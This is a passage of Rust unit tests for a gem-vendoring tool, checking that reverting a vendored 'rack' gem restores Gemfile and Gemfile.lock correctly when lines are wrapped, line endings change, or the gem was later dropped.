                &wired_line.replace("\r\n", ", require: false\r\n"),
            )
        })
        .await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
        assert_eq!(
            left,
            gemfile.replace(
                "gem \"rack\", \"~> 3.1\"\r\n",
                "gem \"rack\", \"~> 3.1\", require: false\r\n"
            )
        );
        assert!(all_crlf(&left), "{left:?}");
        assert_eq!(lock, LOCK_DIRECT);
    }

    /// #2338: the managed block of a transitive gem is this patch's own
    /// text. An option or a comment the user added to its line goes with
    /// the block, in either line ending.
    #[tokio::test]
    async fn revert_edited_managed_block_line_removes_the_block() {
        let managed_line = format!(
            "gem \"rack\", \"3.2.6\", path: \"{}\", require: false",
            copy_rel()
        );
        for nl in ["\n", "\r\n"] {
            let gemfile = GEMFILE_TRANSITIVE.replace('\n', nl);
            for edited_line in [
                format!("{managed_line}, group: :web"),
                format!("{managed_line} # managed, keep"),
                managed_line.replace(", require: false", " # managed, keep"),
                managed_line.replace('"', "'"),
                format!("  {managed_line}"),
            ] {
                let (outcome, left, lock) =
                    revert_after_gemfile_edit(&gemfile, LOCK_TRANSITIVE, |wired| {
                        assert!(wired.contains(&managed_line), "{wired}");
                        wired.replace(&managed_line, &edited_line)
                    })
                    .await;
                assert!(outcome.success, "{edited_line}: {:?}", outcome.error);
                assert!(
                    outcome.warnings.is_empty(),
                    "{edited_line}: {:?}",
                    outcome.warnings
                );
                assert!(!outcome.kept_artifact, "{edited_line}");
                assert_eq!(left, gemfile, "{edited_line}");
                assert_eq!(lock, LOCK_TRANSITIVE, "{edited_line}");
            }
        }
    }

    /// #2782: `rubocop -a` wraps the over-long line of a managed block
    /// onto the next one. The declaration still wires the gem to this
    /// patch's copy at the vendored version, so the block goes whole, in
    /// either line ending.
    #[tokio::test]
    async fn revert_wrapped_managed_block_removes_the_block() {
        let rack_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        let managed_line = format!("{rack_line}, require: false");
        let cases = [
            (
                "rubocop -a: requoted, the last option wrapped",
                format!(
                    "{},\n                        require: false",
                    rack_line.replace('"', "'")
                ),
            ),
            (
                "wrapped, an option added",
                format!("{rack_line},\n  require: false, group: :web"),
            ),
            (
                "one option per line",
                format!("{rack_line},\n  require: false,\n  group: :web"),
            ),
            (
                "wrapped, a comment after the last line",
                format!("{rack_line},\n  require: false # managed, keep"),
            ),
            (
                "wrapped and indented",
                format!("  {rack_line},\n\trequire: false"),
            ),
        ];
        for nl in ["\n", "\r\n"] {
            let gemfile = GEMFILE_TRANSITIVE.replace('\n', nl);
            for (what, edited_lines) in &cases {
                let edited_lines = edited_lines.replace('\n', nl);
                let (outcome, left, lock) =
                    revert_after_gemfile_edit(&gemfile, LOCK_TRANSITIVE, |wired| {
                        assert!(wired.contains(&managed_line), "{wired}");
                        wired.replace(&managed_line, &edited_lines)
                    })
                    .await;
                assert!(outcome.success, "{what}: {:?}", outcome.error);
                assert!(
                    outcome.warnings.is_empty(),
                    "{what}: {:?}",
                    outcome.warnings
                );
                assert!(!outcome.kept_artifact, "{what}");
                assert_eq!(left, gemfile, "{what}");
                assert_eq!(lock, LOCK_TRANSITIVE, "{what}");
            }
        }
    }

    /// #2782: a rewritten declaration the user (or a formatter) wrapped is
    /// restored as the one line it was, around the edit, in either line
    /// ending.
    #[tokio::test]
    async fn revert_wrapped_wired_gemfile_line_restores_one_line() {
        let rack_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        let cases = [
            (
                "an option added on the next line",
                format!("{rack_line},\n         require: false"),
                "gem \"rack\", \"~> 3.1\", require: false".to_string(),
            ),
            (
                "requoted, one option per line, a comment",
                format!(
                    "{},\n  require: false,\n  group: :web # lazy",
                    rack_line.replace('"', "'")
                ),
                "gem 'rack', '~> 3.1', require: false, group: :web # lazy".to_string(),
            ),
            (
                "moved into a group block and wrapped",
                format!("group :test do\n  {rack_line},\n      require: false\nend"),
                "group :test do\n  gem \"rack\", \"~> 3.1\", require: false\nend".to_string(),
            ),
        ];
        for nl in ["\n", "\r\n"] {
            let gemfile = GEMFILE_DIRECT.replace('\n', nl);
            for (what, edited_lines, restored_lines) in &cases {
                let edited_lines = edited_lines.replace('\n', nl);
                let (outcome, left, lock) =
                    revert_after_gemfile_edit(&gemfile, LOCK_DIRECT, |wired| {
                        assert!(wired.contains(&rack_line), "{wired}");
                        wired.replace(&rack_line, &edited_lines)
                    })
                    .await;
                assert!(outcome.success, "{what}: {:?}", outcome.error);
                assert!(
                    outcome.warnings.is_empty(),
                    "{what}: {:?}",
                    outcome.warnings
                );
                assert!(!outcome.kept_artifact, "{what}");
                assert_eq!(
                    left,
                    gemfile.replace(
                        "gem \"rack\", \"~> 3.1\"",
                        &restored_lines.replace('\n', nl)
                    ),
                    "{what}"
                );
                assert_eq!(lock, LOCK_DIRECT, "{what}");
            }
        }
    }

    /// #2782: a patch update repoints the first line of a wrapped
    /// declaration where it stands and records that line. The revert finds
    /// it as written and still restores the statement whole: putting the
    /// original over the first line alone would leave the continuation
    /// behind as a line Ruby cannot parse.
    #[tokio::test]
    async fn revert_after_a_patch_update_over_a_wrapped_line_restores_the_statement() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry1 = e1.unwrap();
        let rack_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        let wrapped = wired.replace(&rack_line, &format!("{rack_line},\n  require: false"));
        assert_ne!(wrapped, wired, "test premise");
        tokio::fs::write(root.join(GEMFILE), &wrapped)
            .await
            .unwrap();

        let mut record2 = record.clone();
        record2.uuid = UUID2.to_string();
        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "re-vendor must succeed: {:?}", r2.error);
        let mut entry2 = e2.expect("re-vendor emits the new ledger entry");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            wrapped.replace(UUID, UUID2),
            "the first line is repointed where it stands (test premise)"
        );

        carry_forward_originals(&entry1, &mut entry2);
        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
        assert_eq!(
            read_pair(&root).await,
            (
                GEMFILE_DIRECT.replace(
                    "gem \"rack\", \"~> 3.1\"",
                    "gem \"rack\", \"~> 3.1\", require: false"
                ),
                LOCK_DIRECT.to_string()
            )
        );
    }

    /// #2782: the same where the original line carried an option, which
    /// the formatter moved onto the continuation line. The recorded first
    /// line no longer shows it, and the original comes back byte for byte,
    /// also after a re-checkout changed the file's line endings. An
    /// option or a comment the user changed on the continuation line
    /// since is kept.
    #[tokio::test]
    async fn revert_after_a_patch_update_over_a_wrapped_line_with_options() {
        const ORIGINAL_LINE: &str = "gem \"rack\", \"~> 3.1\", require: false # web";
        let gemfile = format!("source \"https://rubygems.org\"\n\ngem \"puma\"\n{ORIGINAL_LINE}\n");
        type Edit = fn(&str) -> String;
        let cases: [(&str, Edit, String); 5] = [
            ("wrapped only", |g| g.to_string(), gemfile.clone()),
            (
                "re-checked out with CRLF",
                |g| g.replace('\n', "\r\n"),
                gemfile.replace('\n', "\r\n"),
            ),
            (
                "an option added",
                |g| g.replace("require: false # web", "require: false, group: :web # web"),
                gemfile.replace(
                    ORIGINAL_LINE,
                    "gem \"rack\", \"~> 3.1\", require: false, group: :web # web",
                ),
            ),
            (
                "the option taken off, the comment changed",
                |g| g.replace("require: false # web", "group: :web  # edge"),
                gemfile.replace(
                    ORIGINAL_LINE,
                    "gem \"rack\", \"~> 3.1\", group: :web  # edge",
                ),
            ),
            (
                "the comment removed",
                |g| g.replace("require: false # web", "require: false"),
                gemfile.replace(ORIGINAL_LINE, "gem \"rack\", \"~> 3.1\", require: false"),
            ),
        ];
        for (what, edit, restored) in cases {
            wrapped_patch_update_revert(&gemfile, what, edit, restored).await;
        }
    }

    /// The ways a formatter leaves the managed block's declaration on
    /// more than one line, as text to put where vendor's one line stood:
    /// what `rubocop -a` makes of a block line over 120 characters
    /// (requoted, the last option wrapped), and one option per line.
    fn wrapped_block_declarations() -> [(&'static str, String); 2] {
        let rack_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        [
            (
                "rubocop -a",
                format!(
                    "{},\n                        require: false",
                    rack_line.replace('"', "'")
                ),
            ),
            (
                "one option per line",
                format!("{rack_line},\n  require: false,\n  group: :web"),
            ),
        ]
    }

    /// Vendor rack as a transitive gem, wrap the declaration of its
    /// managed block (`wrap` is the text that takes the place of the
    /// block's one line), then vendor a newer patch over it. Returns the
    /// project, the Gemfile before the update and the two ledger entries,
    /// the second with its originals carried forward as the caller does.
    async fn patch_update_over_a_wrapped_block(
        nl: &str,
        wrap: &str,
    ) -> (tempfile::TempDir, PathBuf, String, VendorEntry, VendorEntry) {
        let gemfile = GEMFILE_TRANSITIVE.replace('\n', nl);
        let (tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_TRANSITIVE).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry1 = e1.unwrap();
        let managed_line = format!(
            "gem \"rack\", \"3.2.6\", path: \"{}\", require: false",
            copy_rel()
        );
        let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        let wrapped = wired.replace(&managed_line, &wrap.replace('\n', nl));
        assert_ne!(wrapped, wired, "test premise");
        tokio::fs::write(root.join(GEMFILE), &wrapped)
            .await
            .unwrap();

        let mut record2 = record.clone();
        record2.uuid = UUID2.to_string();
        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "re-vendor must succeed: {:?}", r2.error);
        let mut entry2 = e2.expect("re-vendor emits the new ledger entry");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            wrapped.replace(UUID, UUID2),
            "the block's declaration is repointed where it stands (test premise)"
        );
        carry_forward_originals(&entry1, &mut entry2);
        (tmp, root, wrapped, entry1, entry2)
    }

    /// #2903: a patch update over the wrapped managed block of a
    /// transitive gem (what `rubocop -a` leaves of a block line over 120
    /// characters), then the revert: the block goes whole and both files
    /// are the pre-vendor ones, as after a patch update over an unwrapped
    /// block. In either line ending.
    #[tokio::test]
    async fn revert_after_a_patch_update_over_a_wrapped_managed_block_removes_the_block() {
        for nl in ["\n", "\r\n"] {
            for (what, wrap) in wrapped_block_declarations() {
                let what = format!("{what}, {nl:?}");
                let (_tmp, root, wrapped, _, entry2) =
                    patch_update_over_a_wrapped_block(nl, &wrap).await;
                // The record is the block as it stands in the file.
                let record = &entry2.wiring[0];
                assert_eq!(record.action, WiringAction::Added, "{what}");
                assert!(record.original.is_none(), "{what}");
                let block = record.new.as_ref().and_then(Value::as_str).unwrap();
                let updated = wrapped.replace(UUID, UUID2);
                assert!(
                    block.starts_with(MANAGED_OPEN) && updated.ends_with(block),
                    "{what}: {block:?}"
                );

                let outcome = revert_gem(&entry2, &root, false).await;
                assert!(outcome.success, "{what}: {:?}", outcome.error);
                assert!(
                    outcome.warnings.is_empty(),
                    "{what}: the ledger's Gemfile record: {:?}\nwarnings: {:?}",
                    entry2.wiring[0],
                    outcome.warnings
                );
                assert!(!outcome.kept_artifact, "{what}");
                assert_eq!(
                    read_pair(&root).await,
                    (
                        GEMFILE_TRANSITIVE.replace('\n', nl),
                        LOCK_TRANSITIVE.to_string()
                    ),
                    "{what}"
                );
            }
        }
    }

    /// #2903: releases up to 5.2 recorded a patch update over a wrapped
    /// managed block as the block's first line, rewritten, with no
    /// original (the gem had no declaration before the block). A ledger
    /// that holds such a record is committed, so the revert reads it as
    /// the block it is: the block goes whole, also after the user joined
    /// the declaration back onto one line.
    #[tokio::test]
    async fn revert_of_a_wrapped_managed_block_recorded_as_a_rewritten_line() {
        for nl in ["\n", "\r\n"] {
            for (what, wrap) in wrapped_block_declarations() {
                for joined in [false, true] {
                    let what = format!("{what}, {nl:?}, joined by hand: {joined}");
                    let (_tmp, root, wrapped, _, mut entry2) =
                        patch_update_over_a_wrapped_block(nl, &wrap).await;
                    let updated = wrapped.replace(UUID, UUID2);
                    let first_line = updated
                        .split('\n')
                        .find(|l| l.starts_with("gem") && l.contains("rack"))
                        .unwrap();
                    entry2.wiring[0] = WiringRecord {
                        file: GEMFILE.to_string(),
                        kind: GEMFILE_WIRING_KIND.to_string(),
                        action: WiringAction::Rewritten,
                        key: Some("rack".to_string()),
                        original: None,
                        new: Some(Value::String(first_line.to_string())),
                    };
                    if joined {
                        let one_line = format!(
                            "gem \"rack\", \"3.2.6\", path: \".socket/vendor/gem/{UUID2}/rack-3.2.6\", require: false"
                        );
                        let edited = updated
                            .replace(&wrap.replace('\n', nl).replace(UUID, UUID2), &one_line);
                        assert_ne!(edited, updated, "{what}: test premise");
                        tokio::fs::write(root.join(GEMFILE), edited).await.unwrap();
                    }

                    let outcome = revert_gem(&entry2, &root, false).await;
                    assert!(outcome.success, "{what}: {:?}", outcome.error);
                    assert!(
                        outcome.warnings.is_empty(),
                        "{what}: {:?}",
                        outcome.warnings
                    );
                    assert!(!outcome.kept_artifact, "{what}");
                    assert_eq!(
                        read_pair(&root).await,
                        (
                            GEMFILE_TRANSITIVE.replace('\n', nl),
                            LOCK_TRANSITIVE.to_string()
                        ),
                        "{what}"
                    );
                }
            }
        }
    }

    /// #2903: a rewritten record with no original is the managed block
    /// only where the gem's declaration stands between the two fence
    /// lines. Outside them the line was the project's own before the
    /// patch, and with its original lost the revert leaves it alone.
    #[tokio::test]
    async fn revert_of_a_rewritten_line_with_no_original_outside_the_block_is_drift() {
        let (_tmp, root, wrapped, _, mut entry2) =
            patch_update_over_a_wrapped_block("\n", &wrapped_block_declarations()[0].1).await;
        let updated = wrapped.replace(UUID, UUID2);
        let first_line = updated.split('\n').find(|l| l.contains("path:")).unwrap();
        entry2.wiring[0] = WiringRecord {
            file: GEMFILE.to_string(),
            kind: GEMFILE_WIRING_KIND.to_string(),
            action: WiringAction::Rewritten,
            key: Some("rack".to_string()),
            original: None,
            new: Some(Value::String(first_line.to_string())),
        };
        // The fences gone: the declaration is the user's now.
        let unfenced = updated
            .replace(&format!("{MANAGED_OPEN}\n"), "")
            .replace(&format!("{MANAGED_CLOSE}\n"), "");
        assert_ne!(unfenced, updated, "test premise");
        tokio::fs::write(root.join(GEMFILE), &unfenced)
            .await
            .unwrap();
        let lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();

        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(
            outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "{:?}",
            outcome.warnings
        );
        assert!(outcome.kept_artifact);
        assert_eq!(read_pair(&root).await, (unfenced, lock));
    }

    /// #2903: the plan of a patch update over a wrapped managed block
    /// carries the block as it stands, every line of the declaration
    /// between the fences, and repoints the first line only.
    #[test]
    fn plan_gemfile_edit_reads_a_wrapped_managed_block_whole() {
        let new_rel = format!(".socket/vendor/gem/{UUID2}/rack-3.2.6");
        for nl in ["\n", "\r\n"] {
            for (what, wrap) in wrapped_block_declarations() {
                let text = format!("{GEMFILE_TRANSITIVE}{MANAGED_OPEN}\n{wrap}\n{MANAGED_CLOSE}\n")
                    .replace('\n', nl);
                let Ok(GemfilePlan::RewireOurs {
                    managed_block,
                    new_line,
                    ..
                }) = plan_gemfile_edit(&text, "rack", "3.2.6", &new_rel)
                else {
                    panic!("{what}: our own block is rewired");
                };
                let updated = text.replace(&copy_rel(), &new_rel);
                let block = &updated[updated.find(MANAGED_OPEN).unwrap()..];
                assert_eq!(managed_block.as_deref(), Some(block), "{what}, {nl:?}");
                assert!(!new_line.contains("require: false"), "{what}: {new_line}");
            }
        }
        // A wrapped declaration with the closing fence missing, or with a
        // line that is not an argument before it, is not the block.
        let rack = format!("gem \"rack\", \"3.2.6\", path: \"{}\",", copy_rel());
        for text in [
            format!("{GEMFILE_TRANSITIVE}{MANAGED_OPEN}\n{rack}\n  require: false\n"),
            format!(
                "{GEMFILE_TRANSITIVE}{MANAGED_OPEN}\n{rack}\n  require: false\ngem \"rake\"\n{MANAGED_CLOSE}\n"
            ),
            format!(
                "{GEMFILE_TRANSITIVE}{MANAGED_OPEN}\n{rack}\n\n  require: false\n{MANAGED_CLOSE}\n"
            ),
        ] {
            let Ok(GemfilePlan::RewireOurs { managed_block, .. }) =
                plan_gemfile_edit(&text, "rack", "3.2.6", &new_rel)
            else {
                panic!("our own declaration is rewired:\n{text}");
            };
            assert!(managed_block.is_none(), "{text}");
        }
    }

    /// #2782: vendor carries the comment behind a positional argument it
    /// drops (`VERSION`) with no option kept. After a patch update over
    /// the wrapped line, a comment the user took off stays off, and an
    /// untouched one comes back with the original.
    #[tokio::test]
    async fn revert_after_a_patch_update_over_a_wrapped_line_with_a_dropped_positional() {
        const ORIGINAL_LINE: &str = "gem \"rack\", RACK_VERSION # web";
        let gemfile = format!(
            "source \"https://rubygems.org\"\n\nRACK_VERSION = \"~> 3.1\"\ngem \"puma\"\n{ORIGINAL_LINE}\n"
        );
        type Edit = fn(&str) -> String;
        let cases: [(&str, Edit, String); 2] = [
            (
                "wrapped, an option added",
                |g| g.to_string(),
                gemfile.replace(
                    ORIGINAL_LINE,
                    "gem \"rack\", RACK_VERSION, require: false # web",
                ),
            ),
            (
                "the comment removed",
                |g| g.replace("require: false # web", "require: false"),
                gemfile.replace(ORIGINAL_LINE, "gem \"rack\", RACK_VERSION, require: false"),
            ),
        ];
        for (what, edit, restored) in cases {
            wrapped_patch_update_revert(&gemfile, what, edit, restored).await;
        }
    }

    /// Vendor rack into `gemfile`, whose wired line ends in ` # web`,
    /// wrap that line with `require: false` on the continuation (the
    /// original's own, or else one the user adds), re-vendor
    /// under a new patch uuid, let the user `edit` the Gemfile, and revert:
    /// the Gemfile is `restored` and the lock [`LOCK_DIRECT`].
    async fn wrapped_patch_update_revert(
        gemfile: &str,
        what: &str,
        edit: fn(&str) -> String,
        restored: String,
    ) {
        {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;
            let (r1, e1, _) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(r1.success, "{what}: {:?}", r1.error);
            let entry1 = e1.unwrap();
            let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            let wrapped = if wired.contains(", require: false # web") {
                wired.replace(", require: false # web", ",\n  require: false # web")
            } else {
                wired.replace(" # web", ",\n  require: false # web")
            };
            assert_ne!(wrapped, wired, "test premise:\n{wired}");
            tokio::fs::write(root.join(GEMFILE), &wrapped)
                .await
                .unwrap();

            let mut record2 = record.clone();
            record2.uuid = UUID2.to_string();
            let (r2, e2, _) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
            assert!(r2.success, "{what}: re-vendor must succeed: {:?}", r2.error);
            let mut entry2 = e2.expect("re-vendor emits the new ledger entry");
            let rewired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            assert_eq!(
                rewired,
                wrapped.replace(UUID, UUID2),
                "{what}: the first line is repointed where it stands (test premise)"
            );
            tokio::fs::write(root.join(GEMFILE), edit(&rewired))
                .await
                .unwrap();

            carry_forward_originals(&entry1, &mut entry2);
            let outcome = revert_gem(&entry2, &root, false).await;
            assert!(outcome.success, "{what}: {:?}", outcome.error);
            assert!(
                outcome.warnings.is_empty(),
                "{what}: {:?}",
                outcome.warnings
            );
            assert_eq!(
                read_pair(&root).await,
                (restored, LOCK_DIRECT.to_string()),
                "{what}"
            );
        }
    }

    /// #2782: a wrapped declaration the unwind cannot read as the one
    /// statement vendor wrote stays drift, and neither file is written: a
    /// comment or a blank line inside the statement, a statement modifier
    /// on its last line, a string or a bracket left open across lines, a
    /// line between the statement and the closing fence, or another
    /// source named on a continuation line.
    #[tokio::test]
    async fn revert_wrapped_but_unreadable_gemfile_writes_neither_file() {
        let rack_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        let managed_line = format!("{rack_line}, require: false");
        let cases = [
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line}, # ours\n  require: false"),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line},\n  # ours\n  require: false"),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line},\n\n  require: false"),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line},\n  require: false if ENV[\"RACK\"]"),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line}, platforms: [\n  :mri]"),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line},\n  require: false\ngem \"base64\""),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line},\n  require: false,"),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                &rack_line,
                format!("{rack_line}, # ours\n  require: false"),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                &rack_line,
                format!("{rack_line},\n  require: false if ENV[\"RACK\"]"),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                &rack_line,
                format!("{rack_line},\n  \">= 3\""),
            ),
            // A comma inside a string or a bracket is not the end of an
            // argument: joining the lines would change the value.
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                &rack_line,
                format!("{rack_line}, require: \"a,\n  b\""),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                &rack_line,
                format!("{rack_line}, platforms: [:mri,\n  :jruby]"),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                format!("{rack_line}, platforms: [:mri,\n  :jruby]"),
            ),
            // Repointed at another source on a continuation line: the
            // Gemfile has not converged, so the lock stays wired.
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                &rack_line,
                "gem \"rack\", \"3.2.6\",\n  git: \"https://example.com/rack.git\"".to_string(),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                &rack_line,
                "gem \"rack\", \"3.2.6\", # pinned\n\n  path: \"../rack\"".to_string(),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                &managed_line,
                "gem \"rack\", \"3.2.6\",\n  git: \"https://example.com/rack.git\"".to_string(),
            ),
        ];
        for (gemfile, lock, wired_line, edited_lines) in cases {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, lock).await;
            let (result, entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{:?}", result.error);
            let entry = entry.unwrap();
            let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            let edited = wired.replace(wired_line.as_str(), &edited_lines);
            assert_ne!(edited, wired, "{edited_lines}");
            tokio::fs::write(root.join(GEMFILE), &edited).await.unwrap();
            let wired_lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap();

            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{edited_lines}: {:?}", outcome.error);
            assert!(
                outcome.drift_skipped(),
                "{edited_lines}: {:?}",
                outcome.warnings
            );
            assert!(outcome.kept_artifact, "{edited_lines}");
            assert_eq!(
                read_pair(&root).await,
                (edited, wired_lock),
                "{edited_lines}"
            );
            assert!(root.join(copy_rel()).exists(), "{edited_lines}");
        }
    }

    /// What `bundle remove rack` and a move to rack 3.2.7 leave of the
    /// [`GEMFILE_DIRECT`] / [`LOCK_DIRECT`] pair: `(what, Gemfile, lock)`.
    fn dropped_gem_pairs() -> [(&'static str, &'static str, &'static str); 2] {
        [
            (
                "bundle remove",
                "source \"https://rubygems.org\"\n\ngem \"puma\"\n",
                "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n\nPLATFORMS\n  arm64-darwin-23\n  ruby\n\nDEPENDENCIES\n  puma\n\nBUNDLED WITH\n   2.5.22\n",
            ),
            (
                "upgrade",
                "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"3.2.7\"\n",
                "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n    rack (3.2.7)\n\nPLATFORMS\n  arm64-darwin-23\n  ruby\n\nDEPENDENCIES\n  puma\n  rack (= 3.2.7)\n\nBUNDLED WITH\n   2.5.22\n",
            ),
        ]
    }

    /// Vendor rack into a fresh [`GEMFILE_DIRECT`] project, then leave the
    /// pair as the user's `gemfile` and `lock`.
    async fn vendored_then_edited(
        gemfile: &str,
        lock: &str,
    ) -> (tempfile::TempDir, PathBuf, VendorEntry) {
        let (tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        tokio::fs::write(root.join(GEMFILE), gemfile).await.unwrap();
        tokio::fs::write(root.join(GEMFILE_LOCK), lock)
            .await
            .unwrap();
        (tmp, root, entry.unwrap())
    }

    /// The pair as it stands on disk.
    async fn read_pair(root: &Path) -> (String, String) {
        (
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
        )
    }

    /// #2325: the user dropped the vendored gem (`bundle remove`) or moved
    /// it to another release, so neither file names the copy any more. That
    /// is not drift: there is nothing to restore, the pair is the user's
    /// and stays byte-identical, and the copy goes so the caller can drop
    /// the ledger record.
    #[tokio::test]
    async fn revert_of_a_gem_the_project_dropped_removes_the_copy() {
        for (what, gemfile, lock) in dropped_gem_pairs() {
            let (_tmp, root, entry) = vendored_then_edited(gemfile, lock).await;

            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{what}: {:?}", outcome.error);
            assert!(!outcome.drift_skipped(), "{what}: {:?}", outcome.warnings);
            assert!(
                outcome.lock_entry_removed(),
                "{what}: {:?}",
                outcome.warnings
            );
            assert!(!outcome.kept_artifact, "{what}");
            assert_eq!(
                read_pair(&root).await,
                (gemfile.to_string(), lock.to_string()),
                "{what}: the user's pair is left alone"
            );
            assert!(
                !root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
                "{what}: the copy nothing references is removed"
            );
        }
    }

    /// #2325: a dry run and a `--preserve-state` revert of a dropped gem
    /// report it the same way, and neither deletes the copy.
    #[tokio::test]
    async fn revert_of_a_dropped_gem_keeps_the_copy_on_a_dry_run_and_under_keep_artifact() {
        for (what, gemfile, lock) in dropped_gem_pairs() {
            for (mode, opts) in [
                ("dry run", RevertOpts::new(true)),
                (
                    "keep artifact",
                    RevertOpts {
                        keep_artifact: true,
                        ..RevertOpts::new(false)
                    },
                ),
            ] {
                let (_tmp, root, entry) = vendored_then_edited(gemfile, lock).await;
                let outcome = revert_gem_opts(&entry, &root, opts).await;
                assert!(outcome.success, "{what}, {mode}: {:?}", outcome.error);
                assert!(
                    !outcome.drift_skipped() && outcome.lock_entry_removed(),
                    "{what}, {mode}: {:?}",
                    outcome.warnings
                );
                assert!(!outcome.kept_artifact, "{what}, {mode}");
                assert_eq!(
                    read_pair(&root).await,
                    (gemfile.to_string(), lock.to_string()),
                    "{what}, {mode}"
                );
                assert!(root.join(copy_rel()).exists(), "{what}, {mode}");
            }
        }
    }

    /// A record that cannot be restored stays drift while either file still
    /// names the copy, in any spelling: bundler may still load the gem from
    /// it, so the copy and both files are kept as found.
    #[tokio::test]
    async fn revert_of_a_dropped_gem_is_drift_while_a_file_names_the_copy() {
        let (_, gemfile, lock) = dropped_gem_pairs()[0];
        let copy = copy_rel();
        let cases = [
            (
                "a Gemfile comment",
                format!("{gemfile}# gem \"rack\", path: \"{copy}\"\n"),
                lock.to_string(),
            ),
            (
                "a Gemfile path spelled with backslashes in another case",
                format!(
                    "{gemfile}gem \"rack\", path: '{}'\n",
                    copy.replace('/', "\\").to_ascii_uppercase()
                ),
                lock.to_string(),
            ),
            (
                "a lock PATH section of another gem",
                gemfile.to_string(),
                format!("PATH\n  remote: {copy}\n  specs:\n    rackup (1.0.0)\n\n{lock}"),
            ),
        ];
        for (what, gemfile, lock) in cases {
            let (_tmp, root, entry) = vendored_then_edited(&gemfile, &lock).await;
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{what}: {:?}", outcome.error);
            assert!(outcome.drift_skipped(), "{what}: {:?}", outcome.warnings);
            assert!(
                !outcome.lock_entry_removed(),
                "{what}: {:?}",
                outcome.warnings
            );
            assert!(outcome.kept_artifact, "{what}");
            assert_eq!(read_pair(&root).await, (gemfile, lock), "{what}");
            assert!(root.join(copy_rel()).exists(), "{what}");
        }
    }

    /// The files route the gem through a copy under ANOTHER patch uuid (a
    /// re-vendor that was interrupted, a merge that kept an older ledger):
    /// the project is still vendored and this entry may hold the only
    /// pre-vendor originals, so it is drift, not a dropped gem. A copy of
    /// another gem, or of another release, under that uuid is no such
    /// reference.
    #[tokio::test]
    async fn revert_keeps_an_entry_whose_gem_is_wired_to_another_uuid() {
